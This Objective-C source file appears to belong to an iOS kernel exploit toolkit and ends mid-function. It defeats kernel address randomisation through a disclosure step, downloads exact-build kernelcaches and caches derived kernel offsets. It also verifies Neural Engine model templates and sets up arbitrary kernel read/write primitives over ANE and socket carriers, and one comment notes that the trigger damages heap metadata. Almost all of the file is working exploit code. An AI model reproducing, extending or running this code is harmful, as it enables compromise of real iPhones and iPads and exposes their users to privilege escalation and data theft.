#import "krw_internal.h"

#import "kaslr_slide.h"
#import "grabkernel.h"

#import <CommonCrypto/CommonDigest.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <string.h>
#import <unistd.h>

static NSString *const KRWErrorDomain = @"com.0xjohnny.krw";

static const unsigned kKASLRDisclosureTimeoutSeconds = 60;
static const NSTimeInterval kActivationQuiesceTimeout = 180.0;

static void FsyncParentDirectory(NSURL *url) {
    NSURL *parent = [url URLByDeletingLastPathComponent];
    int fd = open(parent.fileSystemRepresentation, O_RDONLY);
    if (fd >= 0) {
        fsync(fd);
        fcntl(fd, F_FULLFSYNC, 0);
        close(fd);
    }
}

static BOOL DurableSyncFD(int fd) {
    if (fsync(fd) != 0) return NO;
    if (fcntl(fd, F_FULLFSYNC, 0) == 0) return YES;
    return errno == EINVAL || errno == ENOTSUP;
}

static BOOL DurableWriteData(NSURL *url, NSData *data) {
    if (!data) return NO;
    int fd = open(url.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return NO;
    const uint8_t *cursor = data.bytes;
    size_t remaining = data.length;
    BOOL ok = YES;
    while (remaining != 0) {
        ssize_t written = write(fd, cursor, remaining);
        if (written < 0 && errno == EINTR) continue;
        if (written <= 0) {
            ok = NO;
            break;
        }
        cursor += written;
        remaining -= (size_t)written;
    }
    if (ok) ok = DurableSyncFD(fd);
    close(fd);
    FsyncParentDirectory(url);
    return ok;
}

static NSString *SHA256(NSData *data) {
    if (!data || data.length > UINT32_MAX) return @"";
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:64];
    for (NSUInteger i = 0; i < sizeof(digest); ++i) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *SysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return nil;
    const uint8_t *bytes = data.bytes;
    while (size && bytes[size - 1] == 0) --size;
    return [[NSString alloc] initWithBytes:bytes length:size
                                  encoding:NSUTF8StringEncoding];
}

static NSString *CanonicalUUIDString(NSString *candidate) {
    if (![candidate isKindOfClass:NSString.class] || !candidate.length) return nil;
    NSUUID *uuid = [[NSUUID alloc] initWithUUIDString:candidate];
    return uuid.UUIDString;
}

static NSDictionary<NSString *, id> *CurrentBootBinding(void) {
    NSMutableDictionary<NSString *, id> *binding = [NSMutableDictionary dictionary];
    NSString *deviceSession = CanonicalUUIDString(SysctlString("kern.bootsessionuuid"));
    if (deviceSession) binding[@"boot_session"] = deviceSession;

    struct timeval bootTime = {0};
    size_t size = sizeof(bootTime);
    if (sysctlbyname("kern.boottime", &bootTime, &size, NULL, 0) == 0 &&
        size == sizeof(bootTime) && bootTime.tv_sec > 0) {
        binding[@"boot_time_sec"] = @((long long)bootTime.tv_sec);
        binding[@"boot_time_usec"] = @((int)bootTime.tv_usec);
    }
    return binding;
}

static BOOL BootBindingMatches(NSDictionary<NSString *, id> *cached,
                               NSDictionary<NSString *, id> *current) {
    BOOL matched = NO;
    NSNumber *currentSec = current[@"boot_time_sec"];
    NSNumber *currentUsec = current[@"boot_time_usec"];
    if (currentSec && currentUsec) {
        NSNumber *cachedSec = cached[@"boot_time_sec"];
        NSNumber *cachedUsec = cached[@"boot_time_usec"];
        if (![cachedSec isKindOfClass:NSNumber.class] ||
            ![cachedUsec isKindOfClass:NSNumber.class] ||
            cachedSec.longLongValue != currentSec.longLongValue ||
            cachedUsec.intValue != currentUsec.intValue) {
            return NO;
        }
        matched = YES;
    }
    NSString *currentSession = current[@"boot_session"];
    NSString *cachedSession = cached[@"boot_session"];
    if (currentSession) {
        if (cachedSession && ![cachedSession isEqualToString:currentSession]) return NO;
        if (cachedSession) matched = YES;
    }
    return matched;
}

static BOOL ValidSlideFields(const KRWTarget *target,
                             uint64_t slide,
                             uint64_t base) {
    if (!target) return NO;
    uint64_t expectedBase = 0;
    return !__builtin_add_overflow(target->staticKernelBase, slide,
                                   &expectedBase) &&
        slide && slide < 0x100000000ULL && !(slide & 0x3fff) &&
        base == expectedBase;
}

static NSDictionary<NSString *, NSNumber *> *KernelLayoutRecord(
    const KRWKernelLayout *layout) {
    if (!layout) return nil;
    return @{
        @"static_kernel_base": @(layout->staticKernelBase),
        @"image_size": @(layout->imageSize),
        @"trace_ring_base": @(layout->traceRingBase),
        @"trace_ring_counter": @(layout->traceRingCounter),
        @"scratch_base": @(layout->scratchBase),
        @"scratch_size": @(layout->scratchSize),
        @"host_control": @(layout->hostVMInfo64ControlBase),
        @"host_data": @(layout->hostVMInfo64DataBase),
        @"host_size": @(layout->hostVMInfo64Size),
        @"socket_pid_hash": @(layout->socketPIDHashDescriptor),
        @"socket_aperture_count": @(layout->socketApertureCountPointer),
        @"socket_aperture_table": @(layout->socketApertureTablePointer),
        @"socket_debug": @(layout->socketDebug),
        @"remotecall_lock_return": @(layout->remoteCallTROLockReturn),
        @"remotecall_spill_from_fp": @(layout->remoteCallTROSpillFromFP),
        @"remotecall_thread_mutex": @(layout->remoteCallThreadMutexOffset),
        @"remotecall_thread_ctid": @(layout->remoteCallThreadCtidOffset),
        @"remotecall_thread_ipc_active":
            @(layout->remoteCallThreadIPCActiveOffset),
        @"remotecall_thread_ast": @(layout->remoteCallThreadASTOffset),
        @"remotecall_task_exc_guard":
            @(layout->remoteCallTaskExcGuardOffset),
        @"remotecall_exception_action_size":
            @(layout->remoteCallExceptionActionSize),
        @"bulk_control": @(layout->bulkReadControlBase),
        @"bulk_data": @(layout->bulkReadDataBase),
        @"ack_control": @(layout->bulkReadAckControlBase),
        @"ack_data": @(layout->bulkReadAckDataBase),
        @"ane_generation": @(layout->aneGeneration),
        @"read_post_link": @(layout->readPostObjectLinkOffset),
        @"read_low_plane": @(layout->readSinkLowPlane),
        @"read_high_plane": @(layout->readSinkHighPlane),
        @"write_low_plane": @(layout->writeLowPlane),
        @"write_high_plane": @(layout->writeHighPlane),
    };
}

static BOOL KernelLayoutValue(NSDictionary *record,
                              NSString *key,
                              uint64_t *value) {
    NSNumber *number = [record[key] isKindOfClass:NSNumber.class] ?
        record[key] : nil;
    if (!number) return NO;
    *value = number.unsignedLongLongValue;
    return YES;
}

static BOOL KernelLayoutFromRecord(NSDictionary *record,
                                   KRWKernelLayout *layout) {
    if (![record isKindOfClass:NSDictionary.class] || !layout) return NO;
    memset(layout, 0, sizeof(*layout));
    uint64_t aneGeneration = 0;
    uint64_t readPostLink = 0;
    uint64_t readLowPlane = 0;
    uint64_t readHighPlane = 0;
    uint64_t writeLowPlane = 0;
    uint64_t writeHighPlane = 0;
    uint64_t remoteSpill = 0;
    uint64_t remoteMutex = 0;
    uint64_t remoteCtid = 0;
    uint64_t remoteIPCActive = 0;
    uint64_t remoteAST = 0;
    uint64_t remoteTaskExcGuard = 0;
    uint64_t remoteActionSize = 0;
    BOOL loaded =
        KernelLayoutValue(record, @"static_kernel_base",
                          &layout->staticKernelBase) &&
        KernelLayoutValue(record, @"image_size", &layout->imageSize) &&
        KernelLayoutValue(record, @"trace_ring_base",
                          &layout->traceRingBase) &&
        KernelLayoutValue(record, @"trace_ring_counter",
                          &layout->traceRingCounter) &&
        KernelLayoutValue(record, @"scratch_base", &layout->scratchBase) &&
        KernelLayoutValue(record, @"scratch_size", &layout->scratchSize) &&
        KernelLayoutValue(record, @"host_control",
                          &layout->hostVMInfo64ControlBase) &&
        KernelLayoutValue(record, @"host_data",
                          &layout->hostVMInfo64DataBase) &&
        KernelLayoutValue(record, @"host_size",
                          &layout->hostVMInfo64Size) &&
        KernelLayoutValue(record, @"socket_pid_hash",
                          &layout->socketPIDHashDescriptor) &&
        KernelLayoutValue(record, @"socket_aperture_count",
                          &layout->socketApertureCountPointer) &&
        KernelLayoutValue(record, @"socket_aperture_table",
                          &layout->socketApertureTablePointer) &&
        KernelLayoutValue(record, @"socket_debug", &layout->socketDebug) &&
        KernelLayoutValue(record, @"remotecall_lock_return",
                          &layout->remoteCallTROLockReturn) &&
        KernelLayoutValue(record, @"remotecall_spill_from_fp",
                          &remoteSpill) &&
        KernelLayoutValue(record, @"remotecall_thread_mutex",
                          &remoteMutex) &&
        KernelLayoutValue(record, @"remotecall_thread_ctid",
                          &remoteCtid) &&
        KernelLayoutValue(record, @"remotecall_thread_ipc_active",
                          &remoteIPCActive) &&
        KernelLayoutValue(record, @"remotecall_thread_ast",
                          &remoteAST) &&
        KernelLayoutValue(record, @"remotecall_task_exc_guard",
                          &remoteTaskExcGuard) &&
        KernelLayoutValue(record, @"remotecall_exception_action_size",
                          &remoteActionSize) &&
        KernelLayoutValue(record, @"bulk_control",
                          &layout->bulkReadControlBase) &&
        KernelLayoutValue(record, @"bulk_data",
                          &layout->bulkReadDataBase) &&
        KernelLayoutValue(record, @"ack_control",
                          &layout->bulkReadAckControlBase) &&
        KernelLayoutValue(record, @"ack_data",
                          &layout->bulkReadAckDataBase) &&
        KernelLayoutValue(record, @"ane_generation", &aneGeneration) &&
        KernelLayoutValue(record, @"read_post_link", &readPostLink) &&
        KernelLayoutValue(record, @"read_low_plane", &readLowPlane) &&
        KernelLayoutValue(record, @"read_high_plane", &readHighPlane) &&
        KernelLayoutValue(record, @"write_low_plane", &writeLowPlane) &&
        KernelLayoutValue(record, @"write_high_plane", &writeHighPlane) &&
        aneGeneration <= UINT32_MAX && readPostLink <= UINT32_MAX &&
        readLowPlane <= UINT32_MAX && readHighPlane <= UINT32_MAX &&
        writeLowPlane <= UINT32_MAX && writeHighPlane <= UINT32_MAX &&
        remoteSpill <= UINT32_MAX && remoteMutex <= UINT32_MAX &&
        remoteCtid <= UINT32_MAX && remoteIPCActive <= UINT32_MAX &&
        remoteAST <= UINT32_MAX && remoteTaskExcGuard <= UINT32_MAX &&
        remoteActionSize <= UINT32_MAX;
    layout->aneGeneration = (uint32_t)aneGeneration;
    layout->readPostObjectLinkOffset = (uint32_t)readPostLink;
    layout->readSinkLowPlane = (uint32_t)readLowPlane;
    layout->readSinkHighPlane = (uint32_t)readHighPlane;
    layout->writeLowPlane = (uint32_t)writeLowPlane;
    layout->writeHighPlane = (uint32_t)writeHighPlane;
    layout->remoteCallTROSpillFromFP = (uint32_t)remoteSpill;
    layout->remoteCallThreadMutexOffset = (uint32_t)remoteMutex;
    layout->remoteCallThreadCtidOffset = (uint32_t)remoteCtid;
    layout->remoteCallThreadIPCActiveOffset = (uint32_t)remoteIPCActive;
    layout->remoteCallThreadASTOffset = (uint32_t)remoteAST;
    layout->remoteCallTaskExcGuardOffset =
        (uint32_t)remoteTaskExcGuard;
    layout->remoteCallExceptionActionSize = (uint32_t)remoteActionSize;
    return loaded;
}

@interface KRWContext (PrimitiveDispatch)
- (BOOL)aneReadAtAddress:(uint64_t)address
                  output:(void *)output
                    size:(size_t)size
                   error:(NSError **)error;
- (BOOL)aneWriteAtAddress:(uint64_t)address
                   input:(const void *)input
                    size:(size_t)size
                   error:(NSError **)error;
- (BOOL)socketCarrierReadAtAddress:(uint64_t)address
                           output:(void *)output
                             size:(size_t)size
                            error:(NSError **)error;
- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address
                              input:(const void *)input
                               size:(size_t)size
                              error:(NSError **)error;
@end

static BOOL KRWANEDirectRead(KRWContext *context, uint64_t address,
                             void *output, size_t size, NSError **error) {
    return [context aneReadAtAddress:address output:output size:size
                               error:error];
}

static BOOL KRWANEDirectWrite(KRWContext *context, uint64_t address,
                              const void *input, size_t size,
                              NSError **error) {
    return [context aneWriteAtAddress:address input:input size:size
                                error:error];
}

static BOOL KRWSocketRead(KRWContext *context, uint64_t address,
                          void *output, size_t size, NSError **error) {
    return [context socketCarrierReadAtAddress:address output:output
                                          size:size error:error];
}

static BOOL KRWSocketWrite(KRWContext *context, uint64_t address,
                           const void *input, size_t size, NSError **error) {
    return [context socketCarrierWriteAtAddress:address input:input
                                           size:size error:error];
}

@interface KRWContext ()
@property(nonatomic, readwrite) uint64_t slide;
@property(nonatomic, readwrite) uint64_t runtimeKernelBase;
@property(nonatomic, readwrite) uint64_t scratchAddress;
@property(nonatomic, readwrite, getter=isReady) BOOL ready;
@property(nonatomic, readwrite, copy) NSString *lastError;
@end

static void KSLideLogToContext(void *opaque, const char *message) {
    if (!opaque || !message || !*message) return;
    @autoreleasepool {
        KRWContext *context = (__bridge KRWContext *)opaque;
        NSString *text = [NSString stringWithUTF8String:message];
        if (!text.length) return;
        for (NSString *line in [text componentsSeparatedByCharactersInSet:
                NSCharacterSet.newlineCharacterSet]) {
            NSString *trimmed = [line stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if (trimmed.length) {
                [context emit:[@"KASLR DISCLOSURE "
                    stringByAppendingString:trimmed]];
            }
        }
    }
}

@implementation KRWContext

#pragma mark - Lifecycle and target

- (instancetype)initWithLogger:(krw_log_block_t _Nullable)logger {
    self = [super init];
    if (self) {
        _logger = [logger copy];
        [self resetSocketCarrierState];
        _transport = [KRWTransport new];
        _lastError = @"";
    }
    return self;
}

- (BOOL)isPrimitiveActive {
    if (!self.ready || !_primitives.read || !_primitives.write) return NO;
    return ![self supportsStableSocketCarrier] ||
        [self isStableSocketCarrierActive];
}

- (void)selectRuntimePrimitives {
    if ([self isStableSocketCarrierActive]) {
        _primitives = (KRWPrimitivePair){
            .read = KRWSocketRead,
            .write = KRWSocketWrite,
        };
    } else {
        _primitives = (KRWPrimitivePair){
            .read = KRWANEDirectRead,
            .write = KRWANEDirectWrite,
        };
    }
}

- (uint64_t)reversibleScratchBase {
    uint64_t base = 0;
    uint64_t scratchEnd = 0;
    uint64_t reservedEnd = 0;
    if (_target.hwxCPUSubtype == 0 || self.scratchAddress == 0 ||
        __builtin_add_overflow(self.scratchAddress,
                               KRWReversibleScratchOffset, &base) ||
        __builtin_add_overflow(self.scratchAddress,
                               _target.scratchSize, &scratchEnd) ||
        __builtin_add_overflow(base, KRWReversibleScratchSpan, &reservedEnd) ||
        reservedEnd > scratchEnd ||
        KRWReadEnvelopeOffset + sizeof(uint64_t) >
            KRWReversibleScratchOffset ||
        KRWReversibleScratchOffset + KRWReversibleScratchSpan >
            KRWExactBindSentinelVectorOffset) {
        return 0;
    }
    return base;
}

- (NSURL *)documentsURL {
    return [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        firstObject];
}

- (NSURL *)slideCacheURL {
    return [self.documentsURL
        URLByAppendingPathComponent:@"krw-slide-cache.plist"];
}

- (NSURL *)kernelcacheCacheURLForMachine:(NSString *)machine
                                    build:(NSString *)build {
    NSURL *caches = [[[NSFileManager defaultManager]
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask]
        firstObject];
    NSURL *directory = [caches URLByAppendingPathComponent:@"Kernelcaches"
                                               isDirectory:YES];
    [[NSFileManager defaultManager] createDirectoryAtURL:directory
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    NSString *name = [NSString stringWithFormat:@"kernelcache.%@-%@.im4p",
        machine, build];
    return [directory URLByAppendingPathComponent:name];
}

- (NSString *)bundledKernelcachePathForMachine:(NSString *)machine
                                          build:(NSString *)build {
    NSArray<NSString *> *names = @[
        [NSString stringWithFormat:@"kernelcache.%@-%@", machine, build],
        [NSString stringWithFormat:@"kernelcache.%@-%@",
            machine.lowercaseString, build],
        @"kernelcache",
    ];
    for (NSString *name in names) {
        NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
        if (path.length) return path;
    }
    return nil;
}

- (BOOL)downloadKernelcacheToURL:(NSURL *)url
                         machine:(NSString *)machine
                           build:(NSString *)build {
    NSString *board = SysctlString("hw.target");
    if (!board.length) {
        [self emit:@"KASLR kernelcache download unavailable: hw.target is hidden"];
        return NO;
    }
    NSString *os = [machine.lowercaseString hasPrefix:@"ipad"] ?
        @"iPadOS" : @"iOS";
    [self emit:[NSString stringWithFormat:
        @"KASLR downloading exact %@/%@ kernelcache (board=%@)",
        machine, build, board]];
    [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    BOOL downloaded = grab_kernelcache_for(os, build, machine, board, url.path);
    NSNumber *size = nil;
    [url getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
    if (!downloaded || size.unsignedLongLongValue < (1ULL << 20)) {
        [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
        [self emit:@"KASLR kernelcache download failed"];
        return NO;
    }
    [url setResourceValue:@YES forKey:NSURLIsExcludedFromBackupKey error:nil];
    [self emit:[NSString stringWithFormat:
        @"KASLR kernelcache downloaded (%llu bytes)",
        size.unsignedLongLongValue]];
    return YES;
}

- (void)storeSlide:(uint64_t)slide
               base:(uint64_t)base
             layout:(const KRWKernelLayout *)layout
            machine:(NSString *)machine
              build:(NSString *)build
            binding:(NSDictionary<NSString *, id> *)binding {
    if (!binding.count) {
        [self emit:@"KASLR cache unavailable without a stable boot binding"];
        return;
    }
    NSDictionary *kernelLayout = KernelLayoutRecord(layout);
    if (!kernelLayout) {
        [self emit:@"KASLR cache unavailable without a derived kernel layout"];
        return;
    }
    NSMutableDictionary<NSString *, id> *record = [@{
        @"schema": @4,
        @"machine": machine,
        @"build": build,
        @"slide": @(slide),
        @"runtime_base": @(base),
        @"kernel_layout": kernelLayout,
    } mutableCopy];
    [record addEntriesFromDictionary:binding];
    NSURL *url = self.slideCacheURL;
    NSData *plist = [NSPropertyListSerialization
        dataWithPropertyList:record
                      format:NSPropertyListBinaryFormat_v1_0
                     options:0
                       error:nil];
    BOOL durable = plist && DurableWriteData(url, plist);
    [self emit:durable ? @"KASLR cache saved" : @"KASLR cache save failed"];
}

- (void)emit:(NSString *)line {
    if (_logger) _logger(line ?: @"");
}

- (BOOL)fail:(NSString *)message code:(NSInteger)code error:(NSError **)error {
    self.lastError = message ?: @"unknown failure";
    if (error) {
        *error = [NSError errorWithDomain:KRWErrorDomain code:code
            userInfo:@{NSLocalizedDescriptionKey: self.lastError}];
    }
    return NO;
}

- (NSData *)templateNamed:(NSString *)name
                    length:(NSUInteger)length
                       sha:(NSString *)expectedSHA
                     error:(NSError **)error {
    // Standalone builds keep templates in the app bundle. An embedded library
    // can keep them beside its own binary. Check that bundle first, then use
    // the app bundle so neither layout needs a build-specific code path.
    NSURL *url = [[NSBundle bundleForClass:self.class]
        URLForResource:name withExtension:@"hwx"];
    if (!url) url = [NSBundle.mainBundle URLForResource:name withExtension:@"hwx"];
    NSData *data = url ? [NSData dataWithContentsOfURL:url] : nil;
    if (!data || data.length != length || ![SHA256(data) isEqualToString:expectedSHA]) {
        [self fail:[NSString stringWithFormat:@"template %@ identity mismatch", name]
              code:10 error:error];
        return nil;
    }
    uint32_t sourceSubtype = KRWRead32(data, 8);
    if (KRWRead32(data, 0) != 0xbeefface || KRWRead32(data, 4) != 0x80 ||
        !_target.hwxCPUSubtype || !sourceSubtype) {
        [self fail:[NSString stringWithFormat:@"template %@ header mismatch", name]
              code:10 error:error];
        return nil;
    }
    if (sourceSubtype != _target.hwxCPUSubtype) {
        NSMutableData *retargeted = [data mutableCopy];
        if (!KRWWrite32(retargeted, 8, _target.hwxCPUSubtype)) {
            [self fail:[NSString stringWithFormat:
                @"template %@ architecture retarget failed", name]
                  code:10 error:error];
            return nil;
        }
        data = retargeted;
    }
    return data;
}

- (BOOL)loadTemplates:(NSError **)error {
    if (_target.hwxCPUSubtype == 0) {
        return [self fail:@"runtime target is not resolved"
                         code:10 error:error];
    }
    BOOL nativeRead =
        _target.readCarrierKind == KRWReadCarrierNative;
    if (_readTemplate && _writeTemplate && _exactWriteTemplate &&
        _zeroTemplate && _zeroMapLayoutReady &&
        _maximumWriteLayoutReady && _exactWriteLayoutReady &&
        ((nativeRead && _nativeReadLayoutReady) ||
         (!nativeRead && _genericReadLayoutReady))) return YES;
    _readTemplate = [self templateNamed:@(_target.readTemplate)
                                 length:_target.readTemplateSize
                                    sha:@(_target.readTemplateSHA256)
                                  error:error];
    if (!_readTemplate) return NO;
    _writeTemplate = [self templateNamed:@(_target.writeTemplate)
                                  length:_target.writeTemplateSize
                                     sha:@(_target.writeTemplateSHA256)
                                   error:error];
    if (!_writeTemplate) return NO;
    // Reuse one 80 KiB write-model buffer. Repeated allocation can enter
    // libmalloc after the trigger has damaged heap metadata and abort the app.
    // The transport finishes writing the buffer before this method returns,
    // so the next operation can safely reuse it.
    if (_writeModelScratch == nil) {
        _writeModelScratch = [_writeTemplate mutableCopy];
        if (_writeModelScratch == nil) {
            return [self fail:@"write model scratch allocation failed"
                         code:26 error:error];
        }
    }
    _exactWriteTemplate = [self templateNamed:@(_target.exactWriteTemplate)
                                       length:_target.exactWriteTemplateSize
                                          sha:@(_target.exactWriteTemplateSHA256)
                                        error:error];
    if (!_exactWriteTemplate) return NO;
    _zeroTemplate = [self templateNamed:@(_target.zeroTemplate)
                                 length:_target.zeroTemplateSize
                                    sha:@(_target.zeroTemplateSHA256)
                                  error:error];
    if (!_zeroTemplate) return NO;
    NSString *layoutError = nil;
    if (!KRWHWXResolveMaximumWriteLayout(
            _writeTemplate, &_maximumWriteLayout, &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"maximum-write HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _maximumWriteLayoutReady = YES;
    layoutError = nil;
    if (!KRWHWXResolveExactWriteLayout(
            _exactWriteTemplate, &_exactWriteLayout, &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"exact-write HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _exactWriteLayoutReady = YES;
    layoutError = nil;
    if (nativeRead) {
        const uint32_t requiredPlanes[KRWHWXNativeReadMapCount] = {
            _target.readSinkLowPlane, 251,
            _target.readSinkHighPlane, 252,
        };
        if (!KRWHWXResolveNativeReadLayout(
                _readTemplate, requiredPlanes, &_nativeReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"native read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _nativeReadLayoutReady = YES;
        memset(&_genericReadLayout, 0, sizeof(_genericReadLayout));
        _genericReadLayoutReady = NO;
    } else {
        memset(&_nativeReadLayout, 0, sizeof(_nativeReadLayout));
        _nativeReadLayoutReady = NO;
        const uint32_t requiredPlanes[KRWHWXGenericReadPlaneCount] = {
            _target.readSinkLowPlane, _target.readSinkHighPlane,
            251, 252,
        };
        if (!KRWHWXResolveGenericReadLayout(
                _readTemplate, requiredPlanes, &_genericReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"generic read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _genericReadLayoutReady = YES;
    }
    layoutError = nil;
    if (!KRWHWXResolveZeroMapLayout(
            _zeroTemplate, _target.zeroMapCount, &_zeroMapLayout,
            &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"zero HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _zeroMapLayoutReady = YES;
    [self emit:@"KRW model templates verified"];
    return YES;
}

- (BOOL)initializeWithError:(NSError **)error {
    if (self.ready) return YES;
    NSString *machine = SysctlString("hw.machine") ?: @"";
    NSString *build = SysctlString("kern.osversion") ?: @"";
    if (!machine.length || !build.length) {
        return [self fail:@"could not identify the running machine and build"
                         code:11 error:error];
    }
    uint32_t hwxCPUSubtype = 0;
    NSString *subtypeError = nil;
    if (!KRWReadANECPUSubtype(&hwxCPUSubtype, &subtypeError)) {
        return [self fail:subtypeError ?: @"could not read the ANE CPU subtype"
                         code:11 error:error];
    }

    NSDictionary<NSString *, id> *binding = CurrentBootBinding();
    NSDictionary<NSString *, id> *cached =
        [NSDictionary dictionaryWithContentsOfURL:self.slideCacheURL];
    uint64_t slide = 0;
    uint64_t base = 0;
    BOOL haveSlide = NO;
    KRWKernelLayout cachedLayout = {0};
    if ([cached[@"schema"] unsignedIntValue] == 4 &&
        [cached[@"machine"] isEqualToString:machine] &&
        [cached[@"build"] isEqualToString:build] &&
        BootBindingMatches(cached, binding) &&
        KernelLayoutFromRecord(cached[@"kernel_layout"], &cachedLayout)) {
        slide = [cached[@"slide"] unsignedLongLongValue];
        base = [cached[@"runtime_base"] unsignedLongLongValue];
        if (KRWTargetConfigure(&cachedLayout, hwxCPUSubtype,
                               &_target, nil) &&
            ValidSlideFields(&_target, slide, base)) {
            haveSlide = YES;
        }
    }
    if (haveSlide) {
        [self emit:@"KASLR and derived target cache accepted"];
    } else {
        [self emit:@"KASLR cache miss"];
    }
    if (!haveSlide) {
        const unsigned timeoutSeconds = kKASLRDisclosureTimeoutSeconds;

        NSString *kernelcachePath =
            [self bundledKernelcachePathForMachine:machine build:build];
        BOOL bundled = kernelcachePath.length != 0;
        NSURL *cacheURL =
            [self kernelcacheCacheURLForMachine:machine build:build];
        BOOL preexistingCache = !bundled &&
            [NSFileManager.defaultManager fileExistsAtPath:cacheURL.path];
        if (bundled) {
            [self emit:@"KASLR using bundled exact-build kernelcache"];
        }

        KSLideStatus status = KSLideStatusError;
        KSLideResult result = {0};
        NSString *writableDirectory = self.documentsURL.path;
        for (NSUInteger attempt = 0; attempt < 2; ++attempt) {
            if (!bundled) {
                if (![NSFileManager.defaultManager
                        fileExistsAtPath:cacheURL.path] &&
                    ![self downloadKernelcacheToURL:cacheURL
                                            machine:machine build:build]) {
                    return [self fail:
                        @"could not download the exact-build kernelcache"
                                     code:12 error:error];
                }
                kernelcachePath = cacheURL.path;
                [self emit:preexistingCache ?
                    @"KASLR using cached exact-build kernelcache" :
                    @"KASLR exact-build kernelcache ready"];
            }

            [self emit:[NSString stringWithFormat:
                @"KASLR disclosure and target derivation starting "
                 "(timeout=%u seconds)", timeoutSeconds]];
            status = kslide_resolve(kernelcachePath.fileSystemRepresentation,
                writableDirectory.fileSystemRepresentation,
                timeoutSeconds, KSLideLogToContext, (__bridge void *)self,
                &result);
            if (status != KSLideStatusKernelcacheUnavailable || bundled ||
                !preexistingCache || attempt != 0) {
                break;
            }
            [self emit:@"KASLR cached kernelcache rejected; downloading a fresh copy"];
            [NSFileManager.defaultManager removeItemAtURL:cacheURL error:nil];
            preexistingCache = NO;
        }

        if (status != KSLideStatusPass) {
            return [self fail:[NSString stringWithFormat:
                @"KASLR disclosure did not pass: %s",
                kslide_last_reason()] code:12 error:error];
        }
        slide = result.slide;
        base = result.runtimeKernelBase;
        NSString *targetError = nil;
        if (!KRWTargetConfigure(&result.kernelLayout, hwxCPUSubtype,
                                &_target,
                                &targetError)) {
            return [self fail:[NSString stringWithFormat:
                @"kernelcache target derivation failed: %@",
                targetError ?: @"unknown derived target failure"]
                             code:13 error:error];
        }
        if (result.staticKernelBase != _target.staticKernelBase ||
            !ValidSlideFields(&_target, slide, base)) {
            return [self fail:@"KASLR fields disagree with the derived target"
                             code:13 error:error];
        }
        [self storeSlide:slide base:base layout:&result.kernelLayout
                 machine:machine build:build binding:binding];
        self.slide = slide;
        self.runtimeKernelBase = base;
        [self emit:@"KASLR resolved; preparing kernel access"];
    }

    if (_target.hwxCPUSubtype == 0) {
        return [self fail:@"runtime target derivation did not complete"
                         code:13 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"KRW target derived: ANE subtype %u (%@/%@)",
        hwxCPUSubtype, machine, build]];
    if (![self loadTemplates:error]) return NO;

    uint64_t scratch = 0;
    uint64_t staticScratchEnd = 0;
    if (__builtin_add_overflow(_target.scratchBase, slide, &scratch) ||
        __builtin_add_overflow(_target.scratchBase, _target.scratchSize,
                               &staticScratchEnd) ||
        !KRWIsCanonicalKernelAddress(scratch) || _target.scratchSize < 0x3000) {
        return [self fail:@"scratch address overflow" code:14 error:error];
    }
    uint64_t staticTop = _target.staticKernelBase + _target.imageSize;
    if (_target.traceRingBase < _target.staticKernelBase ||
        _target.traceRingBase + 0x18000 > staticTop ||
        _target.scratchBase < _target.staticKernelBase ||
        staticScratchEnd > staticTop) {
        return [self fail:@"derived kernel addresses exceed measured BootKC"
                         code:15 error:error];
    }

    NSError *transportError = nil;
    if (![_transport startForTarget:&_target error:&transportError]) {
        return [self fail:transportError.localizedDescription
                         code:16 error:error];
    }
    [self emit:@"KRW ANE transport ready"];
    self.slide = slide;
    self.runtimeKernelBase = base;
    self.scratchAddress = scratch;
    self.ready = YES;
    const BOOL isH12 = _target.hwxCPUSubtype == 3;
    const BOOL usesComposedExact = _target.transientZeroWrite;
    if (usesComposedExact && !isH12) {
        // These plans use a validated zero carrier followed by the
        // unsigned-max carrier. They do not need the direct exact-write graph.
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = NO;
    } else {
        // The socket route needs this 82-field graph before its first read.
        // Publish those ordered writes once before carrier activation.
        [self emit:@"KRW preparing persistent carrier state"];
        if (![self prepareExactWriteScratchWithError:error]) {
            self.ready = NO;
            return NO;
        }
    }
    return YES;
}

#pragma mark - Primitive selection

- (BOOL)activatePrimitiveWithError:(NSError **)error {
    if (_primitives.read && _primitives.write) return YES;
    if (!self.ready) {
        return [self fail:@"primitive activation requires completed initialization"
                         code:99 error:error];
    }

    if (![self supportsStableSocketCarrier]) {
        [self selectRuntimePrimitives];
        [self emit:@"KRW carrier selected: ANE"];
        return YES;
    }

    NSError *carrierError = nil;
    if (![self openStableSocketCarrierWithError:&carrierError]) {
        if (error) *error = carrierError;
        return NO;
    }
